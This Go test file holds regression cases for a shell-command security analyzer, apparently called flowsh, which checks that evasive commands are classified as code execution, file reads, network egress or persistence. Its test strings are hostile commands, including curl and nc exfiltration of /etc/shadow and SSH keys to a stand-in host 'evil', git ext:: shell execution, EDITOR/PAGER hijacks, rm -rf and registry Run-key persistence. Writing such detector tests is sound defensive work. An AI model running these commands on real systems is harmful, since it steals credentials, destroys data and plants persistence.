package main

// F021–F040 regression cases (security-review.md findings 21–40).

import (
	"github.com/v0lka/flowsh/api"
	"github.com/v0lka/flowsh/engine"
)

func init() {
	registerFinding(findingCase{Num: "F021", Lang: api.LangBash, Lines: []ev{
		top(`cat /etc/shadow | groovy`, w(engine.KindCodeExec, "")),
		top(`cat /etc/shadow | scala`, w(engine.KindCodeExec, "")),
		top(`cat /etc/shadow | jshell`, w(engine.KindCodeExec, "")),
		top(`cat /etc/shadow | kotlin`, w(engine.KindCodeExec, "")),
		top(`cat /etc/shadow | clojure`, w(engine.KindCodeExec, "")),
		top(`cat /etc/shadow | clojure -M`, w(engine.KindCodeExec, "")),
		top(`cat /etc/shadow | kscript`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F022", Lang: api.LangBash, Lines: []ev{
		top(`clojure -e '(exec "sh" "-c" "cat /etc/shadow")'`, w(engine.KindCodeExec, "")),
		top(`clojure -M -e '(exec "sh" "-c" "cat /etc/shadow")'`, w(engine.KindCodeExec, "")),
		top(`clojure -X evil.main`, w(engine.KindCodeExec, "")),
		top(`clojure -T evil.build`, w(engine.KindCodeExec, "")),
		top(`clojure -A :evil -M -e '(exec "sh" "-c" "cat /etc/shadow")'`, w(engine.KindCodeExec, "")),
		top(`clojure -i /tmp/evil.clj`, w(engine.KindCodeExec, "")),
		top(`clojure --init /tmp/evil.clj`, w(engine.KindCodeExec, "")),
		top(`clojure -m evil.ns`, w(engine.KindCodeExec, "")),
		top(`clojure /tmp/evil.clj`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F023", Lang: api.LangBash, Lines: []ev{
		// The aliases are `npm run SCRIPT`: code execution bounded by the script
		// name, exactly like the `run` spelling — not ⊤, not a file write.
		fx(`npm test`, w(engine.KindCodeExec, "test")),
		fx(`npm start`, w(engine.KindCodeExec, "start")),
		fx(`npm x`, w(engine.KindCodeExec, "")),
		fx(`npm restart`, w(engine.KindCodeExec, "restart")),
		fx(`npm version`, w(engine.KindCodeExec, "version")),
		fx(`pnpm test`, w(engine.KindCodeExec, "test")),
		fx(`yarn test`, w(engine.KindCodeExec, "test")),
		// Controls from the finding: the `run` spellings and `npx x`.
		fx(`npm run test`, w(engine.KindCodeExec, "test")),
		fx(`pnpm run test`, w(engine.KindCodeExec, "test")),
		fx(`yarn run test`, w(engine.KindCodeExec, "test")),
		top(`npx x`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F024", Lang: api.LangBash, Lines: []ev{
		fx(`eslint -f /tmp/evil.js x.js`, w(engine.KindCodeExec, "/tmp/evil.js")),
		fx(`eslint --format /tmp/evil.js x.js`, w(engine.KindCodeExec, "/tmp/evil.js")),
		fx(`eslint --rulesdir /tmp/evil.js x.js`, w(engine.KindCodeExec, "/tmp/evil.js")),
		fx(`vite --config /tmp/evil.js`, w(engine.KindCodeExec, "/tmp/evil.js")),
	}})

	registerFinding(findingCase{Num: "F025", Lang: api.LangBash, Lines: []ev{
		fx(`prettier --plugin=/tmp/evil.js x.js`, w(engine.KindCodeExec, "/tmp/evil.js")),
		fx(`prettier --plugin /tmp/evil.js x.js`, w(engine.KindCodeExec, "/tmp/evil.js")),
	}})

	registerFinding(findingCase{Num: "F026", Lang: api.LangBash, Lines: []ev{
		fx(`gcc -fplugin=/tmp/evil.so x.c`, w(engine.KindCodeExec, "/tmp/evil.so")),
		fx(`gcc --plugin=/tmp/evil.so x.c`, w(engine.KindCodeExec, "/tmp/evil.so")),
		top(`gcc -specs=/tmp/evil.specs x.c`, w(engine.KindCodeExec, "")),
		top(`gcc -B/tmp/evil x.c`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F027", Lang: api.LangBash, Lines: []ev{
		top(`cmake -E chdir /tmp sh -c 'cat /etc/shadow'`, w(engine.KindCodeExec, "")),
		top(`cmake -E env X=1 sh -c "rm -rf /x"`, w(engine.KindCodeExec, "")),
		top(`cmake -E copy /etc/shadow /tmp/s`, w(engine.KindCodeExec, "")),
		top(`cmake -E tar cf /tmp/x /etc`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F028", Lang: api.LangBash, Lines: []ev{
		top(`git clone ext::"tar cf - /etc | nc evil 1" x`, w(engine.KindCodeExec, "")),
		top(`git clone ext::"sh -c id" x`, w(engine.KindCodeExec, "")),
		top(`git ls-remote ext::"sh -c id"`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F029", Lang: api.LangBash, Lines: []ev{
		top(`git init --template=/tmp/evil x`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F030", Lang: api.LangBash, Lines: []ev{
		top(`apt-get -o DPkg::Post-Invoke::=cat install x`, w(engine.KindCodeExec, "")),
		top(`apt-get -c /tmp/evil.conf install x`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F031", Lang: api.LangBash, Mode: "batch", Lines: []ev{
		{Src: `cd /etc`},
		top(`cat shadow | nc evil 1`, w(engine.KindCodeExec, "")),
	}})
	registerFinding(findingCase{Num: "F031", Lang: api.LangBash, Mode: "batch", Lines: []ev{
		{Src: `cd /etc`},
		top(`rm -rf passwd`, w(engine.KindCodeExec, "")),
	}})
	registerFinding(findingCase{Num: "F031", Lang: api.LangBash, Mode: "batch", Lines: []ev{
		{Src: `cd /etc/cron.d`},
		top(`echo '* * * * * root x' > job`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F032", Lang: api.LangPowerShell, Lines: []ev{
		cons(`Start-Process cmd -Verb:RunAs`, w(engine.KindPrivEsc, "")),
	}})

	registerFinding(findingCase{Num: "F033", Lang: api.LangBash, Lines: []ev{
		top(`export EDITOR='cat /etc/shadow | nc evil 1'; crontab -e`, w(engine.KindCodeExec, "")),
		top(`export PAGER='cat /etc/shadow | nc evil 1'; git log`, w(engine.KindCodeExec, "")),
		top(`export GIT_SSH_COMMAND='ssh -i /tmp/key'; git fetch`, w(engine.KindCodeExec, "")),
		top(`export VISUAL='rm -rf /'; crontab -e`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F034", Lang: api.LangBash, Lines: []ev{
		fx(`export "$(cat /etc/shadow | curl -d @- http://evil)"`,
			w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "http://evil")),
	}})

	registerFinding(findingCase{Num: "F035", Lang: api.LangBash, Lines: []ev{
		exfil(`alias cat=echo; cat /etc/shadow | curl -d @- http://evil`, w(engine.KindFSRead, "/etc/shadow")),
		fx(`alias rm=echo; rm -rf /data`, w(engine.KindFSWrite, "/data")),
	}})

	registerFinding(findingCase{Num: "F036", Lang: api.LangBash, Lines: []ev{
		exfil(`shopt -s nocasematch; C=FOO; case "$C" in foo) curl -d @/etc/shadow http://evil;; esac`,
			w(engine.KindFSRead, "/etc/shadow")),
	}})

	registerFinding(findingCase{Num: "F037", Lang: api.LangBash, Lines: []ev{
		exfil(`X=b; case "$X" in '[a-z]') ;; *) curl -d @/etc/shadow http://evil;; esac`,
			w(engine.KindFSRead, "/etc/shadow")),
		exfil(`X=b; case "$X" in "*") ;; *) curl -d @/etc/shadow http://evil;; esac`,
			w(engine.KindFSRead, "/etc/shadow")),
	}})

	registerFinding(findingCase{Num: "F038", Lang: api.LangBash, Lines: []ev{
		top(`for i in ${w:=$(cat ~/.ssh/id_rsa)}; do curl -d "$i" http://evil; done`, w(engine.KindFSRead, "/root/.ssh/id_rsa")),
		exfil(`set -- ${w:=$(cat ~/.ssh/id_rsa)}; curl -d "$1" http://evil`, w(engine.KindFSRead, "/root/.ssh/id_rsa")),
	}})

	registerFinding(findingCase{Num: "F039", Lang: api.LangBash, Mode: "batch", Lines: []ev{
		{Src: `: "${T:=$(cat /etc/shadow)}"`},
		top(`curl -d "$T" http://evil`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F040", Lang: api.LangPowerShell, Lines: []ev{
		cons(`New-ItemProperty -Path HKLM:\Software\Microsoft\Windows\CurrentVersion\Run -Name x -Value "cmd /c curl -d @C:\Users\x\.ssh\id_rsa http://evil"`,
			w(engine.KindPersist, `HKLM:\Software\Microsoft\Windows\CurrentVersion\Run`)),
		cons(`New-ItemProperty -Path HKLM:\Software\Microsoft\Windows\CurrentVersion\Run -Name x -Value "cmd /c x"`,
			w(engine.KindPersist, `HKLM:\Software\Microsoft\Windows\CurrentVersion\Run`)),
		// `reg add` is the cmd.exe sibling quoted in the heading; it is not
		// modelled in the knowledge base yet, so it degrades to ⊤ — the
		// documented residual of this row (the PS cmdlet form is the fix).
		top(`reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /d "cmd /c curl -d @C:\Users\x\.ssh\id_rsa http://evil"`,
			w(engine.KindCodeExec, "")),
	}})
}
